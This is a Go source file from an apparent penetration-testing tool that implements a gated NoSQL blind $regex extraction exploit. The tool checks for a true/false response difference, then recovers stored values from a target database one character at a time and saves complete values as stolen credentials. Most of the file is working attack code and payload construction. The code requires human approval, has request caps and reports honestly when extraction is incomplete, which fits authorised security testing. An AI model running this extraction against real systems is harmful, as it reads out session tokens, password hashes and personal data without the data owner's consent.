package nosqlinject

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/dukotah/tyto/internal/action"
	"github.com/dukotah/tyto/internal/state"
)

// ExtractTool is the EXPLOITATION half: blind character-by-character recovery
// of a stored value through an injectable $regex predicate.
//
// WHY IT IS A SEPARATE TOOL AND WHY IT IS GATED
// =============================================
// nosqlinject sends about fifty requests and reports a differential. This sends
// one request PER CANDIDATE CHARACTER PER POSITION, and each one is a query the
// client's database executes against a predicate the operator wrote. Against a
// production store those two things are not the same act, and the arsenal must
// not let a tool that is one be dispatched as if it were the other:
//
//   - Category is CategoryExploit and MaxRisk is RiskHigh, so an engagement
//     that has not allowed exploitation cannot reach this tool at all.
//   - It implements tool.ApprovalGater and NeedsApproval returns true
//     UNCONDITIONALLY. There is no parameter combination that makes stealing a
//     stored value unattended-safe, so there is no read-only branch to detect.
//     A human approves every extraction, every time.
//   - The request budget is EXPLICIT, small by default, bounded by a hard cap
//     the operator cannot raise, and checked before every single request. When
//     it runs out the tool stops and reports what it got, honestly, rather than
//     continuing or pretending the value is complete.
//
// WHAT IT PROVES, AND WHAT IT WILL NOT CLAIM
// ==========================================
// The method needs a boolean oracle, and the oracle is VERIFIED before any
// extraction begins: a regex that matches everything and a regex that cannot
// match anything must produce DIFFERENT responses. If they do not, the endpoint
// gives no signal, the tool extracts nothing and says so — it never falls back
// to timing, which on a loopback lab is indistinguishable from noise and on a
// real target is indistinguishable from load.
//
// A recovered value is confirmed twice before it is reported as complete: the
// anchored form (^value$) must read as a match and the extended form (^value.)
// must read as a non-match. Without both, the result is reported as a PREFIX,
// the title says so, and no credential is emitted. A partially extracted secret
// claimed as the whole secret is a finding the client cannot act on.
//
// No lab strings: the alphabet is a default the operator can replace, the field
// name comes from params, and nothing here knows what any particular value is.
type ExtractTool struct {
	http *http.Client
}

// NewExtract returns the gated extraction Tool.
func NewExtract() *ExtractTool {
	return &ExtractTool{http: &http.Client{
		Timeout:       8 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}}
}

func (t *ExtractTool) Name() string              { return "nosqlextract" }
func (t *ExtractTool) Category() action.Category { return action.CategoryExploit }
func (t *ExtractTool) MaxRisk() action.RiskLevel { return action.RiskHigh }

// NeedsApproval implements tool.ApprovalGater. Always true: see the type
// comment. Extraction is data exfiltration from a live store, and there is no
// shape of it that should run while nobody is watching.
func (t *ExtractTool) NeedsApproval(map[string]string) bool { return true }

const (
	// extractBudget is the DEFAULT ceiling on requests for one extraction, and
	// it is deliberately small: a 6-character value over the 36-character
	// default alphabet costs at most 2 (oracle) + 6*(1+36) + 1 + 2 = 227.
	extractBudget = 320
	// extractBudgetMax is the hard cap. An operator may raise max_requests up to
	// here and no further; a longer value needs a narrower alphabet or a
	// deliberate decision recorded outside this tool.
	extractBudgetMax = 2048
	// extractMaxLen bounds how many characters are recovered, independently of
	// the request budget.
	extractMaxLen = 24
	// defaultAlphabet is lowercase alphanumerics: what hex ids, slugs, tokens
	// and most machine-generated secrets are made of. Operator-replaceable.
	defaultAlphabet = "0123456789abcdefghijklmnopqrstuvwxyz"
)

func (t *ExtractTool) Execute(ctx context.Context, a action.Action) (action.Result, error) {
	res := action.Result{ActionID: a.ID, Tool: t.Name(), StartedAt: time.Now().UTC()}

	field := strings.TrimSpace(firstNonEmpty(a.Params["param"], a.Params["field"]))
	if field == "" {
		return res.NothingToTest("nosqlextract needs the injectable field to extract through: " +
			"set params.param (and params.endpoint / params.mode when the target URL is not the " +
			"endpoint itself). Run nosqlinject first; it names the field in its finding's Param."), nil
	}

	budget := extractBudget
	if v, err := strconv.Atoi(strings.TrimSpace(a.Params["max_requests"])); err == nil && v > 0 {
		budget = min(v, extractBudgetMax)
	}
	alphabet := strings.TrimSpace(a.Params["alphabet"])
	if alphabet == "" {
		alphabet = defaultAlphabet
	}
	maxLen := extractMaxLen
	if v, err := strconv.Atoi(strings.TrimSpace(a.Params["max_length"])); err == nil && v > 0 {
		maxLen = min(v, extractMaxLen)
	}

	cl := &client{http: t.http, budget: budget}
	s := extractSite(normalizeURL(a.Target), field, a.Params)

	// ---- the oracle, verified before anything is extracted -------------------
	matchAll, err := cl.do(ctx, s, t.regexSpec(s, field, ""))
	if err != nil {
		res.Err = err.Error()
		res.Output = "nosqlextract: " + err.Error()
		res.FinishedAt = time.Now().UTC()
		return res, nil
	}
	nonce := token()
	matchNone, err := cl.do(ctx, s, t.regexSpec(s, field, "^"+nonce+"$"))
	if err != nil {
		res.Err = err.Error()
		res.Output = "nosqlextract: " + err.Error()
		res.FinishedAt = time.Now().UTC()
		return res, nil
	}
	sent := s.sentValues(nonce)
	trueSig, falseSig := matchAll.sig(sent), matchNone.sig(sent)
	if trueSig == falseSig {
		return res.NothingToTest(
			"%s [%s]: a $regex that matches everything and a $regex that cannot match anything "+
				"return the SAME response (HTTP %d), so there is no boolean oracle to extract "+
				"through. Nothing was extracted; no timing fallback was attempted, because a "+
				"timing signal on a shared target is not distinguishable from load.",
			s.endpoint, field, matchAll.code), nil
	}

	// ---- bounded character-by-character recovery ----------------------------
	var prefix strings.Builder
	complete, truncated, budgetOut := false, false, false
	for prefix.Len() < maxLen {
		if cl.exhausted() {
			budgetOut = true
			break
		}
		// Anchored first: it costs one request and ends the loop as soon as the
		// value is whole, instead of burning a whole alphabet to learn the same.
		done, err := t.matches(ctx, cl, s, field, "^"+regexp.QuoteMeta(prefix.String())+"$", sent, trueSig)
		if err != nil {
			budgetOut = true
			break
		}
		if done && prefix.Len() > 0 {
			complete = true
			break
		}
		found := false
		for _, ch := range alphabet {
			if cl.exhausted() {
				budgetOut = true
				break
			}
			hit, err := t.matches(ctx, cl, s, field,
				"^"+regexp.QuoteMeta(prefix.String()+string(ch)), sent, trueSig)
			if err != nil {
				budgetOut = true
				break
			}
			if hit {
				prefix.WriteRune(ch)
				found = true
				break
			}
		}
		if budgetOut || !found {
			truncated = !found && !budgetOut
			break
		}
	}

	value := prefix.String()
	if value == "" {
		return res.NothingToTest(
			"%s [%s]: the boolean oracle works (match/non-match differ) but no character of the "+
				"default or supplied alphabet (%d chars) begins the stored value, so nothing was "+
				"extracted in %d request(s). Supply params.alphabet if the value is not "+
				"lowercase-alphanumeric.", s.endpoint, field, len([]rune(alphabet)), cl.spent), nil
	}

	// ---- confirmation: the extended form must NOT match ---------------------
	if complete {
		ext, err := t.matches(ctx, cl, s, field, "^"+regexp.QuoteMeta(value)+".", sent, trueSig)
		if err != nil || ext {
			// Either the budget ran out before the negative control, or ^value.
			// ALSO matched — which means the value is longer than what was
			// recovered and the anchored hit was not what it looked like.
			complete = false
		}
	}

	title := fmt.Sprintf("NoSQL blind $regex extraction: recovered the full value of %q", field)
	desc := "the stored value was recovered one character at a time through an injectable " +
		"$regex predicate. Completeness is confirmed by two controls: the anchored form ^value$ " +
		"reads as a match and the extended form ^value. reads as a non-match."
	if !complete {
		title = fmt.Sprintf("NoSQL blind $regex extraction: recovered a %d-character PREFIX of %q",
			len(value), field)
		desc = "the stored value is extractable one character at a time through an injectable " +
			"$regex predicate. What is reported is a confirmed PREFIX, not the whole value: " +
			whyIncomplete(budgetOut, truncated, cl.spent, cl.budget)
	}

	res.Findings = append(res.Findings, state.Finding{
		ID:       "NOSQLX-" + a.ID,
		Title:    title,
		Severity: state.SeverityCritical,
		Target:   s.endpoint,
		Param:    field,
		Description: fmt.Sprintf("%s The oracle was verified first: a $regex matching everything "+
			"returned HTTP %d and a $regex that cannot match returned HTTP %d, which is the "+
			"boolean channel every later request reads. %s", desc, matchAll.code, matchNone.code,
			encodingName(s.mode)+" carried each predicate."),
		Evidence: fmt.Sprintf(
			"recovered value: %s\n\noracle TRUE  (matches everything)\n  %s\n  %s\n\noracle FALSE (cannot match)\n  %s\n  %s\n\nrequests spent: %d of a %d budget; alphabet %d chars; complete: %t",
			value, matchAll.desc, matchAll.excerpt(), matchNone.desc, matchNone.excerpt(),
			cl.spent, cl.budget, len([]rune(alphabet)), complete),
		Repro: t.reproLine(s, field, "^"+regexp.QuoteMeta(value)),
		Impact: "any value the injectable predicate is compared against can be read out of the " +
			"store by an unauthenticated caller — session tokens, password hashes, API keys and " +
			"personal data included — without any read permission on the data itself",
		Tool:      t.Name(),
		Validated: true,
		CVSS:      "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
		FoundAt:   time.Now().UTC(),
	})

	// A complete value is a recovered secret; a prefix is not, and submitting a
	// partial secret to the credential store would hand later stages something
	// that cannot authenticate anywhere.
	if complete {
		res.Credentials = append(res.Credentials, state.Credential{
			ID:      "nosqlextract:" + s.endpoint + ":" + field,
			Kind:    state.CredToken,
			Secret:  value,
			Source:  t.Name() + " blind $regex extraction at " + s.endpoint,
			Target:  s.endpoint,
			FoundAt: time.Now().UTC(),
		})
	}

	res.Success = true
	res.Output = fmt.Sprintf("%s [%s]: extracted %d character(s) in %d request(s) of a %d budget; complete=%t",
		s.endpoint, field, len(value), cl.spent, cl.budget, complete)
	res.FinishedAt = time.Now().UTC()
	return res, nil
}

// matches issues one $regex probe and reports whether the response read as the
// oracle's TRUE side.
func (t *ExtractTool) matches(ctx context.Context, cl *client, s site, field, pattern string,
	sent []string, trueSig string) (bool, error) {
	r, err := cl.do(ctx, s, t.regexSpec(s, field, pattern))
	if err != nil {
		return false, err
	}
	return r.sig(sent) == trueSig, nil
}

func (t *ExtractTool) regexSpec(s site, field, pattern string) probeSpec {
	if s.mode == modeJSON {
		return probeSpec{field: field, raw: `{"$regex":` + strconv.Quote(pattern) + `}`}
	}
	return probeSpec{field: field, suffix: "[$regex]", value: pattern}
}

func (t *ExtractTool) reproLine(s site, field, pattern string) string {
	if s.mode == modeJSON {
		return fmt.Sprintf(`POST %s  Content-Type: application/json  {"%s":{"$regex":%s}}`,
			s.endpoint, field, strconv.Quote(pattern))
	}
	return fmt.Sprintf("GET %s?%s[$regex]=%s", s.endpoint, field, pattern)
}

// extractSite builds the request shape for an extraction. Unlike detection, the
// OTHER parameters keep their real values: they are the filter that selects the
// record whose value is being read, and replacing them with random tokens would
// select nothing.
func extractSite(target, field string, params map[string]string) site {
	endpoint := strings.TrimSpace(params["endpoint"])
	if endpoint == "" {
		endpoint = target
	}
	mode := strings.ToLower(strings.TrimSpace(params["mode"]))

	fields := []string{field}
	vals := map[string]string{}
	if u, err := url.Parse(endpoint); err == nil {
		for n, v := range u.Query() {
			if n == field {
				continue
			}
			fields = append(fields, n)
			if len(v) > 0 {
				vals[n] = v[0]
			}
		}
		if mode == "" && len(u.Query()) > 0 {
			mode = modeQuery
		}
	}
	for _, f := range splitList(params["fields"]) {
		if f != field {
			fields = append(fields, f)
		}
	}
	if mode == "" {
		mode = modeJSON
	}

	s := newSite(mode, stripQuery(endpoint), fields, nil, "operator-supplied extraction target")
	for n, v := range vals {
		if _, ok := s.baseline[n]; ok {
			s.baseline[n] = v
		}
	}
	return s
}

func whyIncomplete(budgetOut, truncated bool, spent, budget int) string {
	switch {
	case budgetOut:
		return fmt.Sprintf("the request budget of %d was reached after %d request(s). "+
			"Raise params.max_requests (hard cap %d) or narrow params.alphabet to go further.",
			budget, spent, extractBudgetMax)
	case truncated:
		return "no character of the alphabet extends the prefix and the anchored form does not " +
			"match either, so the next character is outside params.alphabet."
	default:
		return "the length limit was reached; raise params.max_length."
	}
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}
